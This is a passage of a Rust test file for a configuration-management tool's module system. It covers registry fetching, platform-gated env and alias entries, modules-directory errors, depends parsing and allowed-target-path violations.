        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: real\nspec: {}\n",
    )
    .unwrap();
    // A plain file inside modules/ — must be skipped.
    let readme_rel = "modules/README.md";
    std::fs::write(src_dir.path().join(readme_rel), "docs").unwrap();

    let mut index = src_repo.index().unwrap();
    index.add_path(std::path::Path::new(module_rel)).unwrap();
    index.add_path(std::path::Path::new(readme_rel)).unwrap();
    index.write().unwrap();
    let tree_id = index.write_tree().unwrap();
    let tree = src_repo.find_tree(tree_id).unwrap();
    let sig = git2::Signature::now("t", "t@test.com").unwrap();
    src_repo
        .commit(Some("HEAD"), &sig, &sig, "init", &tree, &[])
        .unwrap();
    drop(tree);

    let cache = tempfile::tempdir().unwrap();
    let (printer, _) = Printer::for_test();
    let registry = ModuleRegistryEntry {
        name: "skip-files".to_string(),
        url: file_url(src_dir.path()),
    };

    let modules = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
    // Only the directory module should appear; the plain file must be skipped.
    assert_eq!(modules.len(), 1);
    assert_eq!(modules[0].name, "real");
}

/// `fetch_registry_modules` must silently skip subdirectories under `modules/`
/// that contain no `module.yaml` (line ~208).
#[test]
fn fetch_registry_modules_skips_dirs_without_module_yaml() {
    use crate::config::ModuleRegistryEntry;
    use crate::modules::registry::fetch_registry_modules;
    use crate::output::Printer;
    use crate::test_helpers::file_url;

    let src_dir = tempfile::tempdir().unwrap();
    let src_repo = git2::Repository::init(src_dir.path()).unwrap();

    // A directory without module.yaml + a valid one.
    std::fs::create_dir_all(src_dir.path().join("modules/nospec")).unwrap();
    std::fs::create_dir_all(src_dir.path().join("modules/valid")).unwrap();
    let yaml_rel = "modules/valid/module.yaml";
    std::fs::write(
        src_dir.path().join(yaml_rel),
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: valid\nspec: {}\n",
    )
    .unwrap();
    // placeholder file so git has something to commit from the nospec dir.
    let placeholder = "modules/nospec/.keep";
    std::fs::write(src_dir.path().join(placeholder), "").unwrap();

    let mut index = src_repo.index().unwrap();
    index.add_path(std::path::Path::new(yaml_rel)).unwrap();
    index.add_path(std::path::Path::new(placeholder)).unwrap();
    index.write().unwrap();
    let tree_id = index.write_tree().unwrap();
    let tree = src_repo.find_tree(tree_id).unwrap();
    let sig = git2::Signature::now("t", "t@test.com").unwrap();
    src_repo
        .commit(Some("HEAD"), &sig, &sig, "init", &tree, &[])
        .unwrap();
    drop(tree);

    let cache = tempfile::tempdir().unwrap();
    let (printer, _) = Printer::for_test();
    let registry = ModuleRegistryEntry {
        name: "no-yaml".to_string(),
        url: file_url(src_dir.path()),
    };

    let modules = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
    assert_eq!(modules.len(), 1);
    assert_eq!(modules[0].name, "valid");
}

/// A module's own `spec.env` / `spec.aliases` entries are filtered where its
/// packages are, so a gated entry never becomes part of a host's desired
/// state. Filtering later would mean every consumer of a `ResolvedModule` —
/// the env writer, the plan, drift verification, pending decisions — had to
/// re-apply the gate, and the first one that forgot would export a variable
/// naming a directory that does not exist on this OS.
#[test]
fn resolve_modules_drops_env_and_alias_entries_gated_off_this_platform() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("shell");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: shell
spec:
  env:
    - name: EDITOR
      value: nvim
    - name: PATH
      value: /opt/homebrew/opt/ruby/bin:$PATH
      platforms: [macos]
    - name: BROWSER
      value: xdg-open
      platforms: [linux, freebsd]
  aliases:
    - name: pbcopy
      command: xclip -selection clipboard
      platforms: [linux]
    - name: openf
      command: open
      platforms: [macos]
"#,
    )
    .unwrap();

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let resolved = resolve_modules(
        &["shell".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &test_printer(),
        &refuse_floor_bootstrap,
    )
    .unwrap();

    let names: Vec<&str> = resolved[0].env.iter().map(|e| e.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["EDITOR", "BROWSER"],
        "the macOS-gated PATH declaration is absent on Linux, in declaration order"
    );
    let aliases: Vec<&str> = resolved[0]
        .aliases
        .iter()
        .map(|a| a.name.as_str())
        .collect();
    assert_eq!(aliases, vec!["pbcopy"]);
}

/// Callers delete records on the strength of an empty listing, so only an
/// absent directory gives one.
#[test]
fn a_modules_path_that_is_not_a_directory_is_an_error() {
    let dir = tempfile::tempdir().unwrap();
    assert!(declared_module_dirs(dir.path()).unwrap().is_empty());
    std::fs::write(dir.path().join("modules"), "x").unwrap();
    let err = declared_module_dirs(dir.path()).unwrap_err().to_string();
    assert!(err.contains("cannot read modules directory"), "{err}");
}

#[test]
fn a_modules_link_whose_target_is_gone_is_an_error() {
    let dir = tempfile::tempdir().unwrap();
    let real = dir.path().join("real");
    std::fs::create_dir(&real).unwrap();
    if crate::create_symlink(&real, &dir.path().join("modules")).is_err() {
        return; // a Windows host without the privilege to create links
    }
    assert!(declared_module_dirs(dir.path()).unwrap().is_empty());
    std::fs::remove_dir(&real).unwrap();
    let err = declared_module_dirs(dir.path()).unwrap_err().to_string();
    assert!(err.contains("cannot read modules directory"), "{err}");
}

/// `depends:` is answered by a document that is invalid elsewhere, and a list
/// that cannot be read is told apart from an empty one.
#[test]
fn a_modules_depends_is_read_apart_from_the_rest() {
    let dir = tempfile::tempdir().unwrap();
    let read = |body: &str| {
        std::fs::write(dir.path().join("module.yaml"), body).unwrap();
        module_depends(dir.path())
    };
    let named = Some(vec!["tmux".to_string()]);
    assert_eq!(read("kind: Nope\nspec:\n  depends: [tmux]\n"), named);
    assert_eq!(read("spec: {}\n"), Some(Vec::new()));
    assert_eq!(read("kind: Module\n"), Some(Vec::new()));
    assert_eq!(read("spec:\n  depends: tmux\n"), None);
    assert_eq!(read("spec: [\n"), None);
    std::fs::remove_file(dir.path().join("module.yaml")).unwrap();
    assert_eq!(module_depends(dir.path()), None);
}

/// A listing groups violations by `kind` and `path`, so a module's refusal
/// reports the ones of the constraint it breaks and keeps the module's name.
#[test]
fn a_barred_modules_violation_carries_the_broken_constraints_kind_and_path() {
    let module = LoadedModule {
        name: "tool".to_string(),
        spec: serde_yaml::from_str("files:\n  - source: rc\n    target: /elsewhere/rc\n").unwrap(),
        dir: PathBuf::from("tool"),
        version: None,
        origin: Some("acme".to_string()),
    };
    let mut root = SourceModuleRoot {
        source_name: "acme".to_string(),
        priority: 500,
        modules_dir: PathBuf::from("modules"),
        offered: vec!["tool".to_string()],
        scripts_permitted: false,
        constraints: crate::config::SourceConstraints {
            allowed_target_paths: vec!["/allowed/".to_string()],
            ..Default::default()
        },
    };
    let refusal = resolve::module_refusals(&module, std::slice::from_ref(&root)).remove(0);
    let violation = crate::composition::violation_from_error("acme", refusal);
    assert_eq!(violation.source_name, "acme");
    assert_eq!(violation.kind, "path-not-allowed");
    assert_eq!(violation.path.as_deref(), Some("/elsewhere/rc"));
    assert!(
        violation.detail.starts_with("module 'tool': "),
        "{violation:?}"
    );
    root.constraints.allowed_target_paths.clear();
    assert!(resolve::module_refusals(&module, &[root]).is_empty());
}
